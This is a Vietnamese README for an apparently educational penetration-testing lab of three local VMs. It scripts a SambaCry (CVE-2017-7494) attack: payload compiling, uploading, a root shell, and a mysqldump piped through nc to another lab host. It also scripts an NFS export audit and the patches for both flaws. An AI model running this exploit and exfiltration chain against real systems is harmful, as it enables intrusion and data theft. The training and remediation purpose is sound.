# 🐉 CYBER OPS ACADEMY — Tactical Lab Mô phỏng & Tương tác Máy ảo Thật (192.168.202.0/24)

Dự án cung cấp 2 chế độ diễn tập An toàn Thông tin:
1. **Web Terminal Giả lập (`index.html`)**: Trình giả lập QTerminal trên Kali Linux chạy thuần trên trình duyệt.
2. **AI Pentest Bridge & Tactical Console (`ai_pentest_bridge/`, Port 8080)**: Cầu nối SSH thực thi lệnh thực tế tới 3 máy ảo VMware (Kali Linux, Ubuntu Server, Metasploitable 2), tích hợp AI Copilot phân tích chiến thuật, thu thập Hồ sơ Minh chứng (Evidence Dossier), tự động vá lỗ hổng 1-Click và tính điểm Gamification (XP, Rank, Badges).

---

## 🖥️ Mô hình Tác chiến 3 Máy ảo (Lab Topology)

```text
┌─────────────────────────┐
│     VM1: KALI LINUX     │ (192.168.202.132 / user: kalo)
│   Máy Trinh sát & Quét  │
└────────────┬────────────┘
             │
             ├──────────────────────────────────────┐
             ▼                                      ▼
┌─────────────────────────┐            ┌─────────────────────────┐
│   VM2: UBUNTU SERVER    │            │  VM3: METASPLOITABLE 2  │
│  192.168.202.136:445    │            │  192.168.202.141:111    │
│  Dịch vụ: Samba smbd 4  │            │  Dịch vụ: rpcbind & NFS │
│  Lỗ hổng: CVE-2017-7494 │            │  Lỗi: NFS Export (/ *)  │
│  (SambaCry RCE & SMBv1) │            │  (Mở rộng toàn mạng)    │
└─────────────────────────┘            └─────────────────────────┘
```

---

## 🎯 Hai Kịch bản Toàn trình (End-to-End Tactical Missions)

### 📌 Nhiệm vụ 1: Trinh sát, Khai thác & Khắc phục Samba (Port 445 - Ubuntu)
- **Bước 1 (Recon):** `nmap -sV -p 139,445 192.168.202.136`
- **Bước 2 (Vuln):** `nmap -p 445 --script smb-vuln-cve-2017-7494 192.168.202.136` *(Xác nhận CVE-2017-7494 SambaCry, CVSS 9.8)*
- **Bước 3 (Share Enum):** `smbclient -L //192.168.202.136 -N` *(Phát hiện share `/tmp` cho phép Anonymous Read/Write)*
- **Bước 4 (Compile Payload):** `gcc -shared -fPIC -nostartfiles -o payload.so shell.c`
- **Bước 5 (Upload):** `smbclient //192.168.202.136/tmp -N -c "put payload.so"`
- **Bước 6 (Exploit RCE):** `python3 exploit.py -t 192.168.202.136 -e /tmp/payload.so` *(Nhận Interactive Shell `bash-4.3#`)*
- **Bước 7 (Minh chứng Root):** `whoami` *(Xác nhận quyền `root` / `uid=0`)*
- **Bước 8 (Minh chứng CSDL):** `mysql -u root -e "show databases;"` *(Lộ 7 CSDL: dvwa, metasploit, mysql, owasp10, tikiwiki,...)*
- **Bước 9 (Minh chứng Thất thoát):** `mysqldump -u root -p'' --all-databases | nc 192.168.202.134 9999` *(Exfiltrate 18,452 dòng dữ liệu SQL)*
- **Bước 10 (Tự động Vá qua SSH):** Cấu hình `server min protocol = SMB2` trong `/etc/samba/smb.conf`, restart `smbd`, quét lại xác nhận an toàn.

### 📌 Nhiệm vụ 2: Kiểm toán & Cô lập NFS Export mở rộng (Port 111/2049 — Metasploitable 2)
- **Bước 1 (Recon):** `nmap -sV -p 111,2049 --reason 192.168.202.141` *(Phát hiện rpcbind cổng 111 và NFS cổng 2049)*
- **Bước 2 (Vuln & Listing):** `nmap -p 111,2049 --script nfs-showmount,nfs-ls 192.168.202.141` *(Phát hiện chia sẻ mở rộng `/ *` và liệt kê cây thư mục nội bộ)*
- **Bước 3 (Đối chứng):** `showmount -e 192.168.202.141` *(Xác nhận export `/` mở cho mọi IP `*`)*
- **Bước 4 (Tự động Cô lập qua SSH):** Chặn cổng `111` & `2049` bằng `iptables` (hoặc giới hạn IP trong `/etc/exports`), sau đó quét lại bằng Nmap xác nhận trạng thái `closed`.

---

## 📁 Cấu trúc Module (`ai_pentest_bridge/`, chuẩn < 300 dòng/file)

```text
ai_pentest_bridge/
├── config.json                     # Thông tin IP, tài khoản SSH 3 VM, cấu hình AI
├── run.py                          # Khởi động dịch vụ Web Bridge (Port 8080)
├── requirements.txt                # Thư viện: fastapi, uvicorn, paramiko==3.4.0, requests
├── backend/
│   ├── config_loader.py            # Đọc & lưu động cấu hình 3 VM
│   ├── ssh_manager.py              # Quản lý SSH Client, stream từng dòng phản hồi thực tế
│   ├── scenarios.py                # Định nghĩa 2 kịch bản toàn trình & dữ liệu mô phỏng
│   ├── ai_engine.py                # AI Rule-based State Machine dẫn dắt các bước & đánh giá rủi ro
│   ├── remediator.py               # Tự động hóa vá lỗ hổng từ xa qua SSH & Rollback
│   └── main.py                     # FastAPI REST API & Server-Sent Events (NDJSON)
└── frontend/
    ├── index.html                  # Giao diện Tactical HUD Dark Navy (#0B1120) & 2 Mission Cards
    ├── style.css                   # Định kiểu Tactical Console, Terminal Stream, AI Panel
    ├── evidence.css                # Định kiểu Modal Hồ sơ Minh chứng (Dossier) & Forensics Tags
    ├── evidence.js                 # Quản lý lưu trữ & hiển thị chứng cứ số (CVE, Root, DB Dump)
    ├── gamification.js             # Logic tính XP, Level, Streak và mở khóa Badges
    └── app.js                      # Điều phối tương tác người dùng, stream terminal thời gian thực
```

---

## 🚀 Hướng dẫn Chạy Hệ thống

1. Khởi động các máy ảo trên VMware (Kali: `.132`, Ubuntu: `.136`, Metasploitable2: `.141`).
2. Khởi động AI Tactical Bridge:
   ```powershell
   cd d:\antoan\LABMOPHONG\ai_pentest_bridge
   .\.venv\Scripts\python.exe run.py
   ```
3. Mở trình duyệt truy cập: **`http://127.0.0.1:8080`**.
4. Click **▶ Bắt đầu Chuỗi Nhiệm vụ 1** hoặc **Nhiệm vụ 2** để xem AI Copilot và Terminal phối hợp trình diễn toàn trình.
